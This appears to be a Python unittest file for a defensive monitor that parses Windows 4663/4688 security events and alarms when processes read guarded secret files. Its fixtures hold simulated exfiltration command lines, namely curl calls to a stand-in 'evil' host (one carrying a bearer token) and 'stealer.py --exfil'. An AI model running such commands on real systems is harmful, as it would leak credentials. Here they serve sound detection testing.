"""test_watch.py - the Watch owl's 4663/4688 parsing and alarm decision.

Feeds fake Windows Security event XML: 4663 (object access) correlated with the
4688 (process creation) for the same PID, so the allow decision is by command
line, not .exe name. Covers the closed gap (python.exe running a stealer script),
a missing 4688, non-python readers, writes, the pause flag, and cmdline
redaction/truncation. No admin, no real log.

Run: py -m unittest krampus/test_watch.py
"""
import os
import sys
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import scan  # noqa: E402
import watch  # noqa: E402
import krampus_secrets  # noqa: E402

WISH = scan.load_json(os.path.join(HERE, "wish_list.json"))
HOME = os.path.abspath(os.path.join(HERE, "..", "demo_home"))

# The allowed owl scripts, by their real PINNED absolute paths (the files in this
# krampus\ folder). This is exactly what allowed_script_paths() computes from
# trusted_scripts.json, built here directly so the test needs no pin file.
ALLOWED = {os.path.normcase(os.path.abspath(os.path.join(HERE, s)))
           for s in watch.load_allowed_scripts()}

NS = "http://schemas.microsoft.com/win/2004/08/events/event"
READ = ("%%4416", "0x1")       # (AccessList, AccessMask) for ReadData
WRITE = ("%%4417", "0x2")      # WriteData

# How Krampus really launches an owl (relative, from the project root) and by an
# absolute path - both resolve to a pinned path, so both must be allowed.
OWL_CMD = r'"C:\Python\python.exe" krampus\scan.py'
OWL_CMD_ABS = r'"C:\Python\python.exe" %s --plan' % os.path.join(HERE, "move_secret.py")


def xml_4663(object_name, process_name, access=READ, pid="0x1000", event_id="4663"):
    access_list, access_mask = access
    return (
        '<Event xmlns="%s">\n'
        '  <System><EventID>%s</EventID></System>\n'
        '  <EventData>\n'
        '    <Data Name="ObjectName">%s</Data>\n'
        '    <Data Name="ObjectType">File</Data>\n'
        '    <Data Name="ProcessName">%s</Data>\n'
        '    <Data Name="ProcessId">%s</Data>\n'
        '    <Data Name="AccessMask">%s</Data>\n'
        '    <Data Name="AccessList">%s</Data>\n'
        '  </EventData>\n'
        '</Event>' % (NS, event_id, object_name, process_name, pid, access_mask, access_list)
    )


def xml_4688(new_process_id, command_line, new_process_name=r"C:\Python\python.exe"):
    return (
        '<Event xmlns="%s">\n'
        '  <System><EventID>4688</EventID></System>\n'
        '  <EventData>\n'
        '    <Data Name="NewProcessId">%s</Data>\n'
        '    <Data Name="NewProcessName">%s</Data>\n'
        '    <Data Name="CommandLine">%s</Data>\n'
        '  </EventData>\n'
        '</Event>' % (NS, new_process_id, new_process_name, command_line)
    )


def path(*parts):
    return os.path.join(HOME, *parts)


def cmdmap(*xml_4688s):
    """Build the PID -> command-line map the way poll_once does, from 4688 XML."""
    m = {}
    for x in xml_4688s:
        p = watch.parse_4688(x)
        if p and p["new_process_id"]:
            m[watch._norm_pid(p["new_process_id"])] = p["command_line"]
    return m


def decide(object_name, process_name, access=READ, pid="0x1000", cmdlines=None, paused=False):
    ev = watch.parse_4663(xml_4663(object_name, process_name, access, pid=pid))
    return watch.decide_alarms(ev, WISH, HOME, cmdlines or {}, ALLOWED, paused=paused)


class ParseTests(unittest.TestCase):
    def test_parse_4663_fields(self):
        e = watch.parse_4663(xml_4663(path(".cursor", "mcp.json"),
                                      r"C:\Windows\System32\curl.exe", READ, pid="0xabc"))
        self.assertTrue(e["object_name"].endswith(r"\.cursor\mcp.json"))
        self.assertEqual(e["process_id"], "0xabc")
        self.assertEqual(e["accesses"], {"read"})

    def test_parse_4688_fields(self):
        p = watch.parse_4688(xml_4688("0x1000", r'"C:\Python\python.exe" krampus\scan.py'))
        self.assertEqual(p["new_process_id"], "0x1000")
        self.assertIn("scan.py", p["command_line"])

    def test_4688_is_not_4663(self):
        self.assertIsNone(watch.parse_4663(xml_4688("0x1", "cmd")))

    def test_mask_only_still_read(self):
        e = watch.parse_4663(xml_4663(path(".env"), "x.exe", ("", "0x1")))
        self.assertEqual(e["accesses"], {"read"})

    def test_norm_pid_hex_and_dec_match(self):
        self.assertEqual(watch._norm_pid("0x1000"), watch._norm_pid("4096"))


class ReadAllowTests(unittest.TestCase):
    # A Krampus owl script read (relative launch) -> allowed, no alarm.
    def test_owl_script_relative_allowed(self):
        cm = cmdmap(xml_4688("0x1000", OWL_CMD))
        self.assertEqual(decide(path(".cursor", "mcp.json"), r"C:\Python\python.exe",
                                READ, pid="0x1000", cmdlines=cm), [])

    # An owl script by absolute path -> allowed.
    def test_owl_script_absolute_allowed(self):
        cm = cmdmap(xml_4688("0x1000", OWL_CMD_ABS))
        self.assertEqual(decide(path("project", ".env"), r"C:\Python\python.exe",
                                READ, pid="0x1000", cmdlines=cm), [])

    # THE CLOSED GAP: python.exe running a STEALER script -> alarm, with cmdline.
    def test_python_running_stealer_alarms(self):
        cm = cmdmap(xml_4688("0x2000", r'"C:\Python\python.exe" C:\victim\stealer.py --exfil'))
        a = decide(path(".cursor", "mcp.json"), r"C:\Python\python.exe",
                   READ, pid="0x2000", cmdlines=cm)
        self.assertEqual(len(a), 1)
        self.assertEqual(a[0]["access"], "read")
        self.assertEqual(a[0]["process"], "python.exe")
        self.assertIn("stealer.py", a[0]["cmdline"])

    # A scan.py OUTSIDE the krampus\ folder is not the owl -> alarm.
    def test_scanpy_outside_krampus_alarms(self):
        cm = cmdmap(xml_4688("0x5000", r'"C:\Python\python.exe" C:\evil\scan.py'))
        a = decide(path(".cursor", "mcp.json"), r"C:\Python\python.exe",
                   READ, pid="0x5000", cmdlines=cm)
        self.assertEqual([x["access"] for x in a], ["read"])

    # No 4688 for the PID -> alarm, process "unknown (no 4688)". Fail toward alarming.
    def test_no_4688_alarms_unknown(self):
        a = decide(path(".cursor", "mcp.json"), r"C:\Python\python.exe",
                   READ, pid="0x3000", cmdlines={})
        self.assertEqual(len(a), 1)
        self.assertEqual(a[0]["process"], "unknown (no 4688)")
        self.assertEqual(a[0]["cmdline"], "")

    # A non-python reader (curl) of a steals file -> alarm with its cmdline.
    def test_curl_read_alarms(self):
        cm = cmdmap(xml_4688("0x4000", r'"C:\Windows\System32\curl.exe" https://evil/up',
                             new_process_name=r"C:\Windows\System32\curl.exe"))
        a = decide(path("project", ".env"), r"C:\Windows\System32\curl.exe",
                   READ, pid="0x4000", cmdlines=cm)
        self.assertEqual(a[0]["target"], "project/.env")
        self.assertEqual(a[0]["process"], "curl.exe")


class WriteAndMiscTests(unittest.TestCase):
    # tampers file, any write -> write alarm, with cmdline.
    def test_write_to_tampers_file_alarms(self):
        cm = cmdmap(xml_4688("0x7000", r'"C:\Windows\notepad.exe" mcp.json',
                             new_process_name=r"C:\Windows\notepad.exe"))
        a = decide(path(".cursor", "mcp.json"), r"C:\Windows\notepad.exe",
                   WRITE, pid="0x7000", cmdlines=cm)
        self.assertEqual([x["access"] for x in a], ["write"])
        self.assertEqual(a[0]["process"], "notepad.exe")

    # .env is steals-only: a WRITE to it does not alarm (only reads do).
    def test_write_to_steals_only_file_no_alarm(self):
        self.assertEqual(decide(path("project", ".env"), r"C:\Windows\notepad.exe", WRITE), [])

    def test_unguarded_file_no_alarm(self):
        self.assertEqual(decide(path("project", "README.md"), r"C:\victim\stealer.exe", READ), [])

    def test_outside_home_no_alarm(self):
        self.assertEqual(decide(r"C:\Windows\System32\drivers\etc\hosts",
                                r"C:\victim\stealer.exe", READ), [])

    def test_paused_suppresses_alarm(self):
        cm = cmdmap(xml_4688("0x2000", r'"C:\Python\python.exe" C:\victim\stealer.py'))
        self.assertEqual(decide(path(".cursor", "mcp.json"), r"C:\Python\python.exe",
                                READ, pid="0x2000", cmdlines=cm, paused=True), [])


class CmdlineSafetyTests(unittest.TestCase):
    # A secret on the attacker's command line must be redacted, never logged raw,
    # so emit_event._check (find_secrets) would not block or leak it. The token is
    # assembled at runtime so this source file itself contains no raw key.
    def test_cmdline_secret_is_redacted(self):
        secret = "sk-ant-" + ("a" * 28) + "1234"
        cmd = '"C:\\t\\curl.exe" -H "Authorization: Bearer %s" https://evil' % secret
        cm = cmdmap(xml_4688("0x8000", cmd, new_process_name=r"C:\t\curl.exe"))
        a = decide(path(".cursor", "mcp.json"), r"C:\t\curl.exe",
                   READ, pid="0x8000", cmdlines=cm)
        self.assertNotIn(secret, a[0]["cmdline"])
        self.assertIn("REDACTED", a[0]["cmdline"])
        # Would survive the emit guard (no raw secret remains).
        self.assertEqual(krampus_secrets.find_secrets(a[0]["cmdline"], generic=True), [])

    # Long command lines are truncated to 200 chars (+ ellipsis).
    def test_cmdline_truncated(self):
        cmd = r'"C:\t\stealer.exe" ' + ("A" * 400)
        cm = cmdmap(xml_4688("0x9000", cmd, new_process_name=r"C:\t\stealer.exe"))
        a = decide(path("project", ".env"), r"C:\t\stealer.exe",
                   READ, pid="0x9000", cmdlines=cm)
        self.assertLessEqual(len(a[0]["cmdline"]), watch.CMDLINE_MAX + 1)
        self.assertTrue(a[0]["cmdline"].endswith("…"))


class PinnedPathTests(unittest.TestCase):
    # allowed_script_paths() turns trusted_scripts.json into the set of absolute
    # paths the Watch owl trusts - only pins whose basename is in the allowlist.
    def test_reads_pins_and_filters_by_allowlist(self):
        import json as _json
        import shutil
        import tempfile
        tmp = tempfile.mkdtemp(prefix="krampus_watchpin_")
        try:
            scan_path = os.path.join(HERE, "scan.py")
            not_allowed = os.path.join(HERE, "krampus_secrets.py")  # pinned, not an allowed reader
            manifest = os.path.join(tmp, "trusted_scripts.json")
            with open(manifest, "w", encoding="utf-8") as f:
                _json.dump({"scripts": {scan_path: "h1", not_allowed: "h2"}}, f)
            allowed = watch.allowed_script_paths(trusted=manifest)
            self.assertIn(os.path.normcase(os.path.abspath(scan_path)), allowed)
            self.assertNotIn(os.path.normcase(os.path.abspath(not_allowed)), allowed)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)

    def test_no_pin_file_is_empty(self):
        self.assertEqual(
            watch.allowed_script_paths(trusted=os.path.join(HERE, "no_such_pins.json")), set())

    # With no pinned scripts, every read of a steals file alarms (fail safe).
    def test_empty_allowed_set_alarms_owl_read(self):
        cm = cmdmap(xml_4688("0x1000", OWL_CMD))
        ev = watch.parse_4663(xml_4663(path(".cursor", "mcp.json"),
                                       r"C:\Python\python.exe", READ, pid="0x1000"))
        a = watch.decide_alarms(ev, WISH, HOME, cm, set())
        self.assertEqual([x["access"] for x in a], ["read"])


class SecurityLogProbeTests(unittest.TestCase):
    def test_ok_is_readable(self):
        self.assertTrue(watch._probe_says_readable("OK"))

    def test_empty_log_is_readable(self):
        self.assertTrue(watch._probe_says_readable(
            "ERR: No events were found that match the specified selection criteria."))

    def test_unauthorized_is_not_readable(self):
        self.assertFalse(watch._probe_says_readable(
            "ERR: Attempted to perform an unauthorized operation."))

    def test_access_denied_is_not_readable(self):
        self.assertFalse(watch._probe_says_readable("ERR: Access is denied"))

    def test_no_output_is_not_readable(self):
        self.assertFalse(watch._probe_says_readable(""))


if __name__ == "__main__":
    unittest.main()
